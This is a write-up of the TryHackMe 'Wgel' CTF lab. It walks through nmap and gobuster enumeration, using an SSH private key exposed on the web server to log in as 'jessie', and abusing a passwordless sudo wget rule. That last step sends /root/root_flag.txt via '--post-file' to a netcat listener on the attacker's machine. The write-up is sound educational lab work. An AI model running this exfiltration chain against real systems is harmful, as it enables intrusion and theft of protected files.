---
title: "Wgel CTF"
date: 2026-12-11
description: "A beginner Linux CTF where a username hidden in an HTML comment and an exposed SSH private key lead to initial access, followed by a passwordless sudo Wget misconfiguration that exposes the root flag."
category: ctf
platform: TryHackMe
difficulty: easy
status: solved
tools: [nmap, gobuster, ssh, wget, netcat]
tags: [linux, web-enumeration, ssh, private-key, sudo, privilege-escalation, misconfiguration]
---

Wgel CTF is a beginner-friendly Linux challenge that focuses on enumeration, exposed credentials and insecure sudo permissions. I started by identifying the open services, explored the web server for hidden information, discovered an SSH private key and logged in as a regular user. From there, a misconfigured sudo rule for Wget allowed me to retrieve the root flag without needing an interactive root shell.

All testing was performed against the assigned CTF machine in the lab environment.

## 1. Reconnaissance

### Service and version scan

I started with Nmap to identify which services were running on the target machine.

```bash title="Scan the target for open ports and service versions"
nmap -sV 10.49.162.252
```

![[attachments/Wgel-1.png|Nmap service and version scan]]

The scan identified two open TCP ports:

| Port | Service | Version |
| --- | --- | --- |
| 22/tcp | SSH | OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 |
| 80/tcp | HTTP | Apache httpd 2.4.18 (Ubuntu) |

The remaining 998 ports in Nmap's default TCP port selection were closed. This indicated that the target was running Linux with an accessible web server and SSH service.

SSH would require valid authentication, so I decided to investigate the web server first. An open service or an old version alone does not prove that a machine is exploitable.

## 2. Website enumeration

### Visiting the web server

I opened the target IP address in my browser.

```text title="Open the website"
http://10.49.162.252/
```

![[Wgel-2.png|Apache2 Ubuntu default page]]

The website displayed the standard Apache2 Ubuntu default page. There was no visible login form or application to interact with, but a default landing page does not mean that there are no other resources hosted on the server.

### Inspecting the HTML source

I inspected the page source to look for information that was not visible on the rendered page. Near line 278, I found a developer comment mentioning Jessie.

```html title="Developer comment in the HTML source"
<!-- Jessie don't forget to udate the webiste -->
```

![[Wgel-3.png|HTML source containing the Jessie username hint]]

The comment appeared to be a reminder to update the website. More importantly, it exposed a possible username: `jessie`.

Since SSH was open on port 22, I kept this name in mind as a potential SSH account. At this point it was only a clue, not a confirmed username.

## 3. Directory enumeration with Gobuster

### Discovering /sitemap/

The main page did not reveal much beyond the developer comment. I used Gobuster to search for directories and resources that were not linked from the homepage.

```bash title="Enumerate directories on the web server"
gobuster dir -u http://10.49.162.252 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

![[Wgel-4.png|Gobuster discovering /sitemap and /server-status]]

The scan returned two interesting paths:

| Path | HTTP status | Meaning |
| --- | --- | --- |
| `/sitemap` | 301 | Redirects to `/sitemap/`. |
| `/server-status` | 403 | The server refuses access to this resource. |

I opened `/sitemap/` in the browser. It contained another website, but nothing immediately useful stood out from the visible content.

Instead of stopping there, I continued enumerating inside the newly discovered directory.

### Enumerating inside /sitemap/

I ran another Gobuster scan with `/sitemap/` as the base URL.

```bash title="Enumerate the discovered sitemap directory"
gobuster dir -u http://10.49.162.252/sitemap/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

The command above reconstructs the base scan from my notes; the screenshot does not show the exact wordlist or additional extension options used in the second scan.

![[Wgel-5.png|Gobuster finding the hidden .ssh directory and additional website files]]

The results included several HTML pages, static asset directories and forbidden Apache-related files. The most important discovery was:

```text title="Interesting directory discovered"
/.ssh (Status: 301)
```

A `.ssh` directory is normally used to store SSH keys and configuration files in a user's home directory. Finding one under a public website was unusual and worth investigating.

## 4. Discovering the exposed SSH private key

I opened the hidden directory directly in my browser.

```text title="Open the exposed SSH directory"
http://10.49.162.252/sitemap/.ssh/
```

![[Wgel-6.png|Open directory listing exposing an id_rsa private key]]

Apache displayed a directory listing containing a file named `id_rsa`, approximately 1.6 KB in size. This filename commonly identifies an RSA private key used for SSH authentication.

SSH public-key authentication uses a key pair: the public key is installed on the server, while the corresponding private key is kept securely by the client. Exposing the private key on a publicly accessible web server compromises that separation.

I downloaded the `id_rsa` file through the browser into my local Downloads directory. Combined with the username found earlier in the HTML source, I now had a potential way to authenticate over SSH without knowing the account password.

## 5. Initial access through SSH

### Setting the private key permissions

Before using the downloaded key, I restricted its permissions so that other local users could not read it. OpenSSH may refuse to use a private key if its permissions are too open.

```bash title="Restrict the permissions of the downloaded private key"
chmod 400 /root/Downloads/id_rsa
```

The `400` permission mode gives the file owner read access and grants no permissions to the group or other users. This step is recorded in my handwritten notes rather than shown in a separate terminal screenshot.

### Logging in as Jessie

I attempted SSH authentication using `jessie` as the username and the downloaded private key as the identity file.

```bash title="Connect to the target with the exposed private key"
ssh jessie@10.49.162.252 -i /root/Downloads/id_rsa
```

![[Wgel-7.png|Successful SSH authentication as jessie on CorpOne]]

The login succeeded, confirming that the name found in the HTML comment was a valid SSH username and that the exposed private key could authenticate as that user.

The SSH banner identified the system as Ubuntu 16.04.6 LTS, and the shell prompt showed `jessie@CorpOne`.

### User flag

With access to Jessie's account, the user flag could be found in the Documents directory, as recorded in my notes.

```bash title="Inspect the Documents directory (reference command)"
ls -la ~/Documents/
```

> [!flag] User flag
> Location: Jessie's Documents directory. The flag value and a screenshot of its retrieval are not included in this write-up.

Getting access to Jessie provided an initial foothold. The next objective was to determine whether this account had any permissions that could expose root-protected resources.

## 6. Privilege escalation through Wget

### Checking sudo permissions

After obtaining a shell as Jessie, I checked which commands the account was permitted to execute using sudo.

```bash title="List the current user's sudo permissions"
sudo -l
```

![[Wgel-8.png|Sudo permissions showing passwordless execution of /usr/bin/wget as root]]

The relevant sudo rules were:

```text title="Relevant sudo permissions"
(ALL : ALL) ALL
(root) NOPASSWD: /usr/bin/wget
```

The first rule permits general sudo execution subject to authentication requirements. The second rule is particularly interesting because it explicitly allows Jessie to execute `/usr/bin/wget` as root without entering a password.

Wget is commonly used to download files over HTTP and other supported protocols. It can also send the contents of a local file in an HTTP POST request. Running it as root means it can access files that an ordinary user would normally be unable to read.

The vulnerability here was not necessarily a flaw in Wget itself. It was the sudo configuration granting a powerful program unrestricted elevated access.

### Setting up a listener

To receive the root flag in the lab, I opened a separate terminal on my local machine and started a Netcat listener on TCP port 80.

```bash title="Start a Netcat listener on the local machine"
sudo nc -lvnp 80
```

![[Wgel-9.png|Netcat listening on local TCP port 80]]

My lab machine's IP address was `10.49.78.92`. Netcat would display the incoming connection and its raw data when the target sent an HTTP request.

### Retrieving the root flag

Back in Jessie's SSH session, I ran Wget with the allowed sudo privilege and used its POST-file option to send the contents of the root flag file to the listener.

```bash title="Send the root flag to the local lab listener"
sudo /usr/bin/wget --post-file=/root/root_flag.txt 10.49.78.92
```

![[Wgel-10.png|Root-level Wget sending an HTTP POST request to the listener]]

Because Wget was running as root, it could read `/root/root_flag.txt`. The `--post-file` option placed the file's contents into the body of an HTTP POST request sent to my local machine.

The terminal displayed `HTTP request sent, awaiting response...`. This is expected because Netcat was acting as a raw TCP listener rather than a full HTTP server that returns a valid HTTP response.

### Receiving the root flag

The Netcat terminal received a connection from the target and displayed the incoming HTTP request. After the headers and the blank line separating them from the request body, the contents of the root flag were visible.

![[Wgel-11.png|Netcat receiving the HTTP POST request containing the root flag]]

> [!flag] Root flag
> Successfully retrieved from `/root/root_flag.txt`. The flag value is omitted from the written content.

This completed the final objective of the challenge. I had demonstrated root-level file access through an insecure sudo rule, although I did not obtain an interactive root shell.

---

## What I learned

- **Service enumeration gives direction.** Identifying SSH and HTTP helped me prioritize the web server instead of attempting authentication without any credentials.
- **HTML comments can leak useful information.** The developer comment exposed a potential username that later turned out to be valid. Information does not need to appear on the visible webpage to be publicly accessible.
- **Enumeration should be repeated as new paths are discovered.** The first Gobuster scan revealed `/sitemap/`, but the second scan revealed the much more valuable `.ssh` directory. Stopping after the first scan would have missed the key.
- **HTTP status codes are clues, not proof of a vulnerability.** A `301` response can point toward a directory or redirected resource, while a `403` means that access was refused.
- **Private keys are credentials.** The exposed `id_rsa` file was sufficient to authenticate as Jessie. SSH key-based authentication is only secure if the private key is kept secret and protected with appropriate permissions.
- **Always inspect sudo permissions after initial access.** The `sudo -l` output revealed the passwordless Wget rule, which was the key to completing the root objective.
- **Legitimate tools can become dangerous with excessive privileges.** Wget is a normal file-transfer utility, but running it as root allowed it to read a protected file and send its contents elsewhere. This is why sudo rules should follow the principle of least privilege.
- **Understand how data moves across the network.** The Netcat listener helped me observe the structure of an HTTP POST request, including its headers and body, and understand how the file contents were transferred.
- **Root file access is not the same as a root shell.** The challenge demonstrated the ability to read a root-protected file through an elevated command, not an interactive session as the root user.

The main lesson from Wgel CTF was that small security misconfigurations can form a complete attack chain. A leaked username, a public private key and an unsafe sudo rule were enough to complete the challenge without relying on a known software CVE.

## Explanation of each command

| Command | What it does |
| --- | --- |
| `nmap -sV 10.49.162.252` | Scans the target's default TCP port selection and attempts to identify the services and versions on open ports. `-sV` enables service/version detection. |
| Open `http://10.49.162.252/` | Visits the target web server over HTTP to inspect the visible webpage. |
| View page source | Displays the HTML returned by the server, including comments that are not visible on the rendered page. |
| `gobuster dir -u http://10.49.162.252 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` | Searches for hidden web paths using a wordlist. `dir` selects directory enumeration mode, `-u` specifies the base URL and `-w` specifies the wordlist. |
| Open `/sitemap/` | Visits the directory discovered during the first Gobuster scan. |
| `gobuster dir -u http://10.49.162.252/sitemap/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` | Reconstructed base command for a second enumeration pass inside `/sitemap/` rather than at the website root. |
| Open `/sitemap/.ssh/` | Inspects the exposed directory listing, revealing `id_rsa`. |
| Download `id_rsa` | Saves the exposed SSH private key to the local machine through the browser. |
| `chmod 400 /root/Downloads/id_rsa` | Restricts the key to owner-only read access. The first `4` means read permission; the two zeros remove group and other permissions. |
| `ssh jessie@10.49.162.252 -i /root/Downloads/id_rsa` | Connects to the target over SSH as Jessie. `-i` specifies the private key to use for authentication. |
| `ls -la ~/Documents/` | Reference command for inspecting Jessie's Documents directory. `-l` shows detailed entries, `-a` includes hidden files and `~` refers to the current user's home directory. |
| `sudo -l` | Lists commands the current user is allowed to run through sudo and any applicable restrictions, such as `NOPASSWD`. |
| `sudo nc -lvnp 80` | Starts Netcat with elevated privileges on port 80. `-l` enables listening, `-v` enables verbose output, `-n` disables name resolution and `-p 80` specifies the local port. |
| `sudo /usr/bin/wget --post-file=/root/root_flag.txt 10.49.78.92` | Executes the sudo-authorized Wget binary as root and sends the specified file's contents in an HTTP POST request to the local lab machine. |
